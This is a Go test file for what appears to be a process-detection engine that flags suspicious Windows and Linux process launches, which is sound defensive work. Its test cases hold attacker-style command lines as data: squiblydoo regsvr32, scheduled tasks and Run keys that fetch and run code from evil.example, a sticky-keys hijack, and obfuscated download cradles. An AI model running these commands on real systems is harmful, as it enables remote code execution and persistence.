package detect

import (
	"encoding/base64"
	"testing"
	"unicode/utf16"

	"github.com/HPK13/proctrace/internal/event"
	"github.com/HPK13/proctrace/internal/lineage"
	"github.com/HPK13/proctrace/rules"
)

func proc(name, path, cmd, parent string) event.Process {
	p := event.Process{PID: 1234, PPID: 1000, Name: name, Executable: path, CommandLine: cmd}
	if parent != "" {
		p.Parent = &event.Parent{PID: 1000, Name: parent}
		p.ParentStatus = lineage.StatusVerified
	} else {
		p.ParentStatus = lineage.StatusExited
	}
	return p
}

func withOriginal(p event.Process, original string) event.Process {
	p.PE = &event.PE{OriginalFileName: original}
	return p
}

// spoofed sets the real creator reported by ETW (the parent PID is 1000).
func spoofed(p event.Process, creatorPID int, name, path string) event.Process {
	p.CreatorPID, p.CreatorName, p.CreatorExecutable = creatorPID, name, path
	return p
}

// psEncode builds a PowerShell -EncodedCommand payload (Base64 of UTF-16LE).
func psEncode(script string) string {
	u := utf16.Encode([]rune(script))
	b := make([]byte, 2*len(u))
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestDefaultRules(t *testing.T) {
	e, err := Load(rules.Default, "embedded")
	if err != nil {
		t.Fatal(err)
	}
	const sys = `C:\Windows\System32\`
	const ps = sys + `WindowsPowerShell\v1.0\powershell.exe`
	tests := []struct {
		name string
		p    event.Process
		want []string // rule IDs expected, in any order
	}{
		{"word spawns powershell", proc("powershell.exe", ps, "powershell.exe -nop", "WINWORD.EXE"), []string{"PT-W001"}},
		{"normal svchost", proc("svchost.exe", sys+"svchost.exe", "", "services.exe"), nil},
		{"svchost wrong parent", proc("svchost.exe", sys+"svchost.exe", "", "explorer.exe"), []string{"PT-W002"}},
		{"svchost unknown parent does not fire", proc("svchost.exe", sys+"svchost.exe", "", ""), nil},
		{"svchost outside system32", proc("svchost.exe", `C:\Users\bob\AppData\Local\Temp\svchost.exe`, "", "services.exe"), []string{"PT-W004", "PT-W013"}},
		{"lookalike scvhost", proc("scvhost.exe", `C:\Users\Public\scvhost.exe`, "", "explorer.exe"), []string{"PT-W005", "PT-W013"}},
		{"lookalike with space", proc("lsass .exe", `C:\ProgramData\lsass .exe`, "", "explorer.exe"), []string{"PT-W005", "PT-W013"}},
		{"cyrillic homoglyph", proc("svchоst.exe", "", "", ""), []string{"PT-W005", "PT-W006"}},
		{"encoded powershell", proc("powershell.exe", "", "powershell -w hidden -enc SQBFAFgA", "cmd.exe"), []string{"PT-W007", "PT-W027"}},
		{"installer's hidden PowerShell is only a weak signal", proc("powershell.exe", sys+`WindowsPowerShell\v1.0\powershell.exe`, `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Get-AppxPackage -Name 'Microsoft.VisualStudioCode' | Select-Object -ExpandProperty PackageFullName"`, "CodeSetup-stable.tmp"), []string{"PT-W027"}},
		{"hidden window spelled -win 1", proc("powershell.exe", "", "powershell -win 1 -c Get-Date", "cmd.exe"), []string{"PT-W027"}},
		{"visible PowerShell", proc("powershell.exe", "", "powershell -NoProfile -c Get-Date", "explorer.exe"), nil},
		{"plain powershell", proc("powershell.exe", "", "powershell.exe -File build.ps1", "explorer.exe"), nil},
		{"squiblydoo", proc("regsvr32.exe", "", `regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll`, "cmd.exe"), []string{"PT-W009"}},
		{"linux webshell", proc("sh", "/usr/bin/dash", "sh -c id", "nginx"), []string{"PT-L001"}},
		{"swapped letters svhcost", proc("svhcost.exe", `C:\Users\Public\x\svhcost.exe`, "", "explorer.exe"), []string{"PT-W005", "PT-W013"}},
		{"missing letter svhost", proc("svhost.exe", `D:\svhost.exe`, "", "explorer.exe"), []string{"PT-W005"}},
		{"real sihost is not a lookalike (seen on Windows 11)",
			withOriginal(proc("sihost.exe", sys+"sihost.exe", "sihost.exe", "svchost.exe"), "sihost.exe"), nil},
		{"real LsaIso is not a lookalike (seen on Windows 11)", proc("LsaIso.exe", "", "", "wininit.exe"), nil},
		{"two edits scvhst in Temp", proc("scvhst.exe", `C:\Users\bob\AppData\Local\Temp\scvhst.exe`, "", "explorer.exe"), []string{"PT-W015", "PT-W013"}},
		{"two edits lsass64 on D:", proc("lsass64.exe", `D:\tools\lsass64.exe`, "", "explorer.exe"), []string{"PT-W015"}},
		{"real sihost copied to Temp", proc("sihost.exe", `C:\Users\bob\AppData\Local\Temp\sihost.exe`, "", "explorer.exe"), []string{"PT-W015", "PT-W013"}},
		{"real iexplore is not a lookalike", proc("iexplore.exe", `C:\Program Files\Internet Explorer\iexplore.exe`, "", "explorer.exe"), nil},
		{"real taskhost in System32 (Windows 7)", proc("taskhost.exe", sys+"taskhost.exe", "", "services.exe"), nil},
		{"taskhost outside System32", proc("taskhost.exe", `D:\taskhost.exe`, "", "explorer.exe"), []string{"PT-W005"}},
		{"spoofed parent", spoofed(proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "explorer.exe"), 666, "evil.exe", `C:\Users\bob\evil.exe`), []string{"PT-W016"}},
		{"UAC elevation by svchost is not spoofing", spoofed(proc("mmc.exe", sys+"mmc.exe", "mmc.exe", "explorer.exe"), 900, "svchost.exe", sys+"svchost.exe"), nil},
		{"fake svchost outside System32 is still spoofing", spoofed(proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "explorer.exe"), 666, "svchost.exe", `C:\Users\Public\svchost.exe`), []string{"PT-W016"}},
		{"creator equals parent", spoofed(proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "explorer.exe"), 1000, "explorer.exe", `C:\Windows\explorer.exe`), nil},
		{"Defender update stub started by Windows Update (seen on Windows 11)",
			spoofed(proc("MpSigStub.exe", sys+"MpSigStub.exe", `C:\WINDOWS\system32\MpSigStub.exe /stub 1.1.24010.2001 /payload 1.463.549.0 /MpWUStub /program C:\WINDOWS\SoftwareDistribution\Download\Install\AM_Delta_Patch_1.463.542.0.exe WD /q`, "wuaucltcore.exe"),
				10844, "AM_Delta_Patch_1.463.542.0.exe", `C:\Windows\SoftwareDistribution\Download\Install\AM_Delta_Patch_1.463.542.0.exe`), nil},
		{"Defender patch name in a user folder is still spoofing",
			spoofed(proc("MpSigStub.exe", sys+"MpSigStub.exe", "", "wuaucltcore.exe"),
				666, "AM_Delta_Patch_1.0.exe", `C:\Users\bob\Downloads\AM_Delta_Patch_1.0.exe`), []string{"PT-W016"}},
		{"Defender patch spawning something other than MpSigStub is still spoofing",
			spoofed(proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "wuaucltcore.exe"),
				10844, "AM_Delta_Patch_1.463.542.0.exe", `C:\Windows\SoftwareDistribution\Download\Install\AM_Delta_Patch_1.463.542.0.exe`), []string{"PT-W016"}},
		{"MpSigStub copy outside System32 is still spoofing",
			spoofed(proc("MpSigStub.exe", `C:\Users\Public\MpSigStub.exe`, "", "wuaucltcore.exe"),
				10844, "AM_Delta_Patch_1.463.542.0.exe", `C:\Windows\SoftwareDistribution\Download\Install\AM_Delta_Patch_1.463.542.0.exe`), []string{"PT-W016", "PT-W013"}},
		// Folders inside System32 that ordinary users can write to must not
		// count as "in System32" (seen as AppLocker bypass paths).
		{"fake svchost in spool color folder",
			proc("svchost.exe", sys+`spool\drivers\color\svchost.exe`, "", "services.exe"), []string{"PT-W004", "PT-W017"}},
		{"fake svchost in color folder as creator is still spoofing",
			spoofed(proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "explorer.exe"), 666, "svchost.exe", sys+`spool\drivers\color\svchost.exe`), []string{"PT-W016"}},
		{"taskhost in System32 Tasks is a lookalike",
			proc("taskhost.exe", sys+`Tasks\taskhost.exe`, "", "explorer.exe"), []string{"PT-W005", "PT-W017"}},
		{"MpSigStub copy in color folder is still spoofing",
			spoofed(proc("MpSigStub.exe", sys+`spool\drivers\color\MpSigStub.exe`, "", "wuaucltcore.exe"),
				10844, "AM_Delta_Patch_1.463.542.0.exe", `C:\Windows\SoftwareDistribution\Download\Install\AM_Delta_Patch_1.463.542.0.exe`), []string{"PT-W016", "PT-W017"}},
		{"Defender patch in a subfolder of Install is still spoofing",
			spoofed(proc("MpSigStub.exe", sys+"MpSigStub.exe", "", "wuaucltcore.exe"),
				666, "AM_Delta_Patch_1.0.exe", `C:\Windows\SoftwareDistribution\Download\Install\AM_Delta_Patch_x\AM_Delta_Patch_1.0.exe`), []string{"PT-W016"}},
		{"two-edit lookalike in Windows Tasks", proc("scvhst.exe", `C:\Windows\Tasks\scvhst.exe`, "", "explorer.exe"), []string{"PT-W015", "PT-W017"}},
		{"two-edit lookalike in System32 Tasks", proc("scvhst.exe", sys+`Tasks\scvhst.exe`, "", "explorer.exe"), []string{"PT-W017"}},
		{"real System32 binaries are not in a writable folder", proc("spoolsv.exe", sys+"spoolsv.exe", "", "services.exe"), nil},
		{"real svchost in SysWOW64", proc("svchost.exe", `C:\Windows\SysWOW64\svchost.exe`, "", "services.exe"), nil},
		// Persistence (PT-W018 to PT-W026). Each rule is tied to the tool
		// doing the work, so "cmd /c schtasks ..." alerts on schtasks only.
		{"task created", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /create /tn AcmeUpdate /tr "C:\Program Files\Acme\update.exe" /sc daily`, "cmd.exe"), []string{"PT-W018"}},
		{"task runs hidden PowerShell", proc("schtasks.exe", sys+"schtasks.exe", `C:\Windows\system32\schtasks.exe /Create /SC ONLOGON /TN x /TR "powershell -w hidden -c iex(irm http://evil.example/a)"`, "cmd.exe"), []string{"PT-W018", "PT-W026"}},
		{"task runs a Public-folder program", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /create /tn x /tr C:\Users\Public\a.exe /sc minute /mo 5`, "cmd.exe"), []string{"PT-W018", "PT-W026"}},
		{"task created with carets", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /cr^eate /tn x /tr C:\Windows\Temp\a.exe /sc onstart`, "cmd.exe"), []string{"PT-W018", "PT-W026"}},
		{"task action changed", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /change /tn x /tr "mshta http://evil.example/a.hta"`, "cmd.exe"), []string{"PT-W018", "PT-W026"}},
		{"task disabled is not persistence", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /change /tn x /disable`, "cmd.exe"), nil},
		{"task query", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /query /fo list /v`, "cmd.exe"), nil},
		{"task run", proc("schtasks.exe", sys+"schtasks.exe", `schtasks /run /tn x`, "cmd.exe"), nil},
		{"cmd wrapping schtasks alerts only on schtasks", proc("cmd.exe", sys+"cmd.exe", `cmd.exe /c schtasks /create /tn x /tr C:\Users\Public\a.exe /sc daily`, "explorer.exe"), nil},
		{"task registered from PowerShell", proc("powershell.exe", ps, `powershell.exe -NoProfile -Command "$a = New-ScheduledTaskAction -Execute 'C:\Users\Public\a.exe'; Register-ScheduledTask -TaskName x -Action $a -Trigger (New-ScheduledTaskTrigger -AtLogOn)"`, "explorer.exe"), []string{"PT-W018", "PT-W026"}},
		{"task registered in encoded PowerShell", proc("powershell.exe", ps, "powershell -enc "+psEncode(`Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute 'wscript.exe' -Argument 'C:\Users\Public\a.vbs')`), "explorer.exe"), []string{"PT-W007", "PT-W018", "PT-W026"}},
		{"listing tasks in PowerShell", proc("powershell.exe", ps, `powershell -c Get-ScheduledTask | Where State -eq Ready`, "explorer.exe"), nil},
		{"Run key added", proc("reg.exe", sys+"reg.exe", `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Acme /d "C:\Program Files\Acme\acme.exe" /f`, "cmd.exe"), []string{"PT-W019"}},
		{"Run key runs a temp program", proc("reg.exe", sys+"reg.exe", `reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v x /d "C:\Users\bob\AppData\Local\Temp\x.exe" /f`, "cmd.exe"), []string{"PT-W019", "PT-W026"}},
		{"RunOnce runs mshta from a URL", proc("reg.exe", sys+"reg.exe", `reg add HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce /v x /d "mshta http://evil.example/a.hta"`, "cmd.exe"), []string{"PT-W019", "PT-W026"}},
		{"Run key read", proc("reg.exe", sys+"reg.exe", `reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "cmd.exe"), nil},
		{"unrelated key", proc("reg.exe", sys+"reg.exe", `reg add HKCU\Software\Acme /v Theme /d dark /f`, "cmd.exe"), nil},
		{"key that only starts with Run", proc("reg.exe", sys+"reg.exe", `reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RuntimeBroker /v x /d 1`, "cmd.exe"), nil},
		{"Run key from PowerShell", proc("powershell.exe", ps, `powershell -c "Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name x -Value 'wscript.exe C:\Users\Public\x.vbs'"`, "explorer.exe"), []string{"PT-W019", "PT-W026"}},
		{"Run key read from PowerShell", proc("powershell.exe", ps, `powershell -c Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run`, "explorer.exe"), nil},
		{"sticky keys debugger", proc("reg.exe", sys+"reg.exe", `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d C:\Windows\System32\cmd.exe /f`, "cmd.exe"), []string{"PT-W020"}},
		{"Winlogon Userinit appended", proc("reg.exe", sys+"reg.exe", `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /d "C:\Windows\system32\userinit.exe,C:\Users\Public\x.exe" /f`, "cmd.exe"), []string{"PT-W020"}},
		{"SilentProcessExit monitor", proc("reg.exe", sys+"reg.exe", `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v MonitorProcess /d C:\Users\Public\x.exe`, "cmd.exe"), []string{"PT-W020"}},
		{"IFEO exploit mitigation is not a hijack", proc("reg.exe", sys+"reg.exe", `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\app.exe" /v MitigationOptions /t REG_BINARY /d 0001 /f`, "cmd.exe"), nil},
		{"Winlogon shell from PowerShell", proc("powershell.exe", ps, `powershell -c "Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name Shell -Value 'explorer.exe,C:\Users\Public\x.exe'"`, "explorer.exe"), []string{"PT-W020"}},
		{"service created", proc("sc.exe", sys+"sc.exe", `sc.exe create AcmeSvc binPath= "C:\Program Files\Acme\svc.exe" start= auto`, "msiexec.exe"), []string{"PT-W021"}},
		{"service runs a Public-folder program", proc("sc.exe", sys+"sc.exe", `sc create Evil binPath= "C:\Users\Public\svc.exe" start= auto`, "cmd.exe"), []string{"PT-W021", "PT-W026"}},
		{"service created on another host", proc("sc.exe", sys+"sc.exe", `sc \\srv01 create x binpath= C:\Windows\Temp\x.exe`, "cmd.exe"), []string{"PT-W021", "PT-W026"}},
		{"service binary changed to cmd", proc("sc.exe", sys+"sc.exe", `sc config Spooler binPath= "cmd /c C:\Users\Public\x.exe"`, "cmd.exe"), []string{"PT-W021", "PT-W026"}},
		{"service start type changed", proc("sc.exe", sys+"sc.exe", `sc config Spooler start= auto`, "cmd.exe"), nil},
		{"service query", proc("sc.exe", sys+"sc.exe", `sc query state= all`, "cmd.exe"), nil},
		{"service from PowerShell", proc("powershell.exe", ps, `powershell -c New-Service -Name x -BinaryPathName C:\Windows\Temp\x.exe`, "explorer.exe"), []string{"PT-W021", "PT-W026"}},
		{"service ImagePath edited in the registry", proc("reg.exe", sys+"reg.exe", `reg add HKLM\SYSTEM\CurrentControlSet\Services\x /v ImagePath /t REG_EXPAND_SZ /d C:\Users\Public\x.exe /f`, "cmd.exe"), []string{"PT-W021"}},
		{"WMI event filter", proc("wmic.exe", sys+`wbem\WMIC.exe`, `wmic /namespace:\\root\subscription PATH __EventFilter CREATE Name=x, EventNameSpace=root\cimv2, QueryLanguage=WQL, Query="SELECT * FROM __InstanceModificationEvent WITHIN 60"`, "cmd.exe"), []string{"PT-W022"}},
		{"WMI process list", proc("wmic.exe", sys+`wbem\WMIC.exe`, `wmic process list brief`, "cmd.exe"), nil},
		{"copy into Startup", proc("cmd.exe", sys+"cmd.exe", `cmd.exe /c copy C:\Users\bob\Downloads\x.exe "C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\"`, "explorer.exe"), []string{"PT-W023"}},
		{"redirect into Startup", proc("cmd.exe", sys+"cmd.exe", `cmd /c echo start calc > "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\a.bat"`, "explorer.exe"), []string{"PT-W023"}},
		{"download into Startup", proc("curl.exe", sys+"curl.exe", `curl.exe -o "C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.exe" https://evil.example/x`, "cmd.exe"), []string{"PT-W023"}},
		{"copy to Startup via GetFolderPath", proc("powershell.exe", ps, `powershell -c "Copy-Item .\x.exe ([Environment]::GetFolderPath('Startup'))"`, "explorer.exe"), []string{"PT-W023"}},
		{"opening the Startup folder", proc("explorer.exe", `C:\Windows\explorer.exe`, `explorer.exe shell:startup`, "explorer.exe"), nil},
		{"program running from Startup", proc("x.exe", `C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.exe`, "", "explorer.exe"), []string{"PT-W024"}},
		{"script running from Startup", proc("wscript.exe", sys+"wscript.exe", `"C:\Windows\System32\WScript.exe" "C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.vbs"`, "explorer.exe"), []string{"PT-W025"}},
		{"batch file running from all-users Startup", proc("cmd.exe", sys+"cmd.exe", `C:\Windows\system32\cmd.exe /c ""C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\run me.bat" "`, "explorer.exe"), []string{"PT-W025"}},
		{"no creator known (snapshot collector)", proc("cmd.exe", sys+"cmd.exe", "cmd.exe", "explorer.exe"), nil},
		{"real explorer is not a lookalike", proc("explorer.exe", `C:\Windows\explorer.exe`, "", "userinit.exe"), nil},

		// Evasion cases fixed in v0.2.
		{"-enco prefix of -EncodedCommand", proc("powershell.exe", ps, "powershell -enco SQBFAFgA", "explorer.exe"), []string{"PT-W007"}},
		{"unicode en dash", proc("powershell.exe", ps, "powershell \u2013encodedcommand SQBFAFgA", "explorer.exe"), []string{"PT-W007"}},
		{"concatenated IEX", proc("powershell.exe", ps, `powershell -c "I"+"EX"(gc x.txt)`, "explorer.exe"), []string{"PT-W007"}},
		{"backtick obfuscation", proc("powershell.exe", ps, "powershell -c i`e`x (gc x.txt)", "explorer.exe"), []string{"PT-W007"}},
		{"renamed powershell spawned by word",
			withOriginal(proc("update.exe", `C:\Users\bob\Downloads\update.exe`, "update.exe -nop", "WINWORD.EXE"), "PowerShell.EXE.MUI"),
			[]string{"PT-W001", "PT-W014"}},
		{"renamed certutil downloading",
			withOriginal(proc("svc.exe", `D:\tools\svc.exe`, "svc.exe -urlcache -f http://x/a.exe a.exe", "cmd.exe"), "CertUtil.exe"),
			[]string{"PT-W010", "PT-W014"}},
		{"real powershell is not renamed", withOriginal(proc("powershell.exe", ps, "powershell -File a.ps1", "explorer.exe"), "PowerShell.EXE.MUI"), nil},
		{"defender platform excepted",
			proc("MsMpEng.exe", `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2\MsMpEng.exe`, "", "services.exe"), nil},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			dets, score := e.Evaluate(tc.p)
			got := map[string]bool{}
			for _, d := range dets {
				got[d.RuleID] = true
			}
			if len(got) != len(tc.want) {
				t.Fatalf("got %v, want %v", dets, tc.want)
			}
			for _, id := range tc.want {
				if !got[id] {
					t.Fatalf("missing %s; got %v", id, dets)
				}
			}
			if len(tc.want) == 0 && score != 0 {
				t.Fatalf("score %d for clean process", score)
			}
		})
	}
}

func TestEditDistance(t *testing.T) {
	cases := []struct {
		a, b string
		want int
	}{
		{"scvhost.exe", "svchost.exe", 1}, // adjacent swap counts once
		{"svhost.exe", "svchost.exe", 1},
		{"sihost.exe", "svchost.exe", 2},
		{"lsaiso.exe", "lsass.exe", 2},
		{"lsass .exe", "lsass.exe", 1},
		{"abc", "abc", 0},
	}
	for _, c := range cases {
		if got := editDistance(c.a, c.b); got != c.want {
			t.Errorf("editDistance(%q, %q) = %d, want %d", c.a, c.b, got, c.want)
		}
	}
}

func TestSpoofReason(t *testing.T) {
	e, err := Load(rules.Default, "embedded")
	if err != nil {
		t.Fatal(err)
	}
	dets, _ := e.Evaluate(spoofed(proc("cmd.exe", "", "", "explorer.exe"), 666, "evil.exe", `C:\evil.exe`))
	want := "created by evil.exe (PID 666) but claims parent explorer.exe (PID 1000)"
	if len(dets) != 1 || dets[0].Reason != want {
		t.Fatalf("got %v, want reason %q", dets, want)
	}
}

func TestEncodedPayloadIsDecoded(t *testing.T) {
	e, err := New([]Rule{{ID: "dl", Score: 50, Match: Match{
		Name:             []string{"powershell.exe"},
		CommandLineRegex: []string{"downloadstring"},
	}}})
	if err != nil {
		t.Fatal(err)
	}
	payload := psEncode("IEX (New-Object Net.WebClient).DownloadString('http://x/a')")
	dets, _ := e.Evaluate(proc("powershell.exe", "", "powershell -NoP -e "+payload, "explorer.exe"))
	if len(dets) != 1 {
		t.Fatalf("expected detection from decoded payload, got %v", dets)
	}
	if want := "decoded -EncodedCommand payload matches downloadstring"; dets[0].Reason != "process powershell.exe; "+want {
		t.Fatalf("reason = %q", dets[0].Reason)
	}
}

func TestNormalizeCommandLine(t *testing.T) {
	cases := map[string]string{
		`cmd /c p^o^w^e^r^s^h^e^l^l -c "x"`: `cmd /c powershell -c x`,
		"a   b\t c":                         "a b c",
		"\u2014enc":                         "-enc",
		`'Down'+'loadString'`:               "DownloadString",
	}
	for in, want := range cases {
		if got := NormalizeCommandLine(in); got != want {
			t.Errorf("NormalizeCommandLine(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestExceptSuppresses(t *testing.T) {
	e, err := New([]Rule{{ID: "x", Score: 10,
		Match:  Match{PathContains: []string{`\temp\`}},
		Except: Excepts{{PathPrefix: []string{`c:\temp\trusted\`}}},
	}})
	if err != nil {
		t.Fatal(err)
	}
	if d, _ := e.Evaluate(proc("a.exe", `C:\Temp\trusted\a.exe`, "", "")); d != nil {
		t.Fatalf("except did not suppress: %v", d)
	}
	if d, _ := e.Evaluate(proc("a.exe", `C:\Temp\other\a.exe`, "", "")); len(d) != 1 {
		t.Fatalf("rule did not fire outside the exception: %v", d)
	}
}

func TestRiskScore(t *testing.T) {
	e, err := New([]Rule{
		{ID: "a", Score: 70, Match: Match{Name: []string{"x.exe"}}},
		{ID: "b", Score: 30, Match: Match{Name: []string{"x.exe"}}},
		{ID: "c", Score: 99, Match: Match{Name: []string{"x.exe"}}},
	})
	if err != nil {
		t.Fatal(err)
	}
	dets, score := e.Evaluate(event.Process{Name: "X.EXE"})
	if dets[0].RuleID != "c" || score != 100 {
		t.Fatalf("top=%s score=%d, want c / 100", dets[0].RuleID, score)
	}
}

func TestLookalikeEditsValidated(t *testing.T) {
	if _, err := New([]Rule{{ID: "x", Match: Match{NameLookalike: []string{"a.exe"}, LookalikeEdits: 3}}}); err == nil {
		t.Fatal("name_lookalike_edits 3 accepted")
	}
}

func TestDuplicateIDRejected(t *testing.T) {
	_, err := New([]Rule{{ID: "a", Match: Match{Name: []string{"x"}}}, {ID: "a", Match: Match{Name: []string{"y"}}}})
	if err == nil {
		t.Fatal("expected duplicate id error")
	}
}

func TestExceptList(t *testing.T) {
	data := []byte(`{"rules":[{"id":"x","score":10,"match":{"path_contains":["\\temp\\"]},
		"except":[{"path_prefix":["c:\\temp\\a\\"]},{"name":["b.exe"]}]}]}`)
	e, err := Load(data, "test")
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range []event.Process{
		proc("x.exe", `C:\Temp\a\x.exe`, "", ""),
		proc("b.exe", `C:\Temp\other\b.exe`, "", ""),
	} {
		if d, _ := e.Evaluate(p); d != nil {
			t.Errorf("%s: not excepted: %v", p.Executable, d)
		}
	}
	if d, _ := e.Evaluate(proc("c.exe", `C:\Temp\other\c.exe`, "", "")); len(d) != 1 {
		t.Errorf("rule did not fire outside both exceptions: %v", d)
	}
}

func TestEmptyBlocksRejected(t *testing.T) {
	for name, data := range map[string]string{
		"empty except":      `{"rules":[{"id":"x","match":{"name":["a.exe"]},"except":{}}]}`,
		"empty except item": `{"rules":[{"id":"x","match":{"name":["a.exe"]},"except":[{"name":["b.exe"]},{}]}]}`,
		"empty list":        `{"rules":[{"id":"x","match":{"name":["a.exe"]},"except":{"name":[]}}]}`,
		"empty match":       `{"rules":[{"id":"x","match":{}}]}`,
	} {
		if _, err := Load([]byte(data), "test"); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

func TestDirConditions(t *testing.T) {
	e, err := New([]Rule{{ID: "x", Score: 10, Match: Match{Name: []string{"a.exe"}, Dir: []string{`C:\Windows\System32\`}}}})
	if err != nil {
		t.Fatal(err)
	}
	for path, want := range map[string]bool{
		`C:\Windows\System32\a.exe`:                     true,
		`\\?\C:\WINDOWS\system32\a.exe`:                 true,
		`C:\Windows\System32\spool\drivers\color\a.exe`: false,
		`C:\Windows\System32x\a.exe`:                    false,
		`a.exe`:                                         false,
		``:                                              false,
	} {
		if d, _ := e.Evaluate(proc("a.exe", path, "", "")); (len(d) == 1) != want {
			t.Errorf("%q: fired=%v, want %v", path, len(d) == 1, want)
		}
	}
}
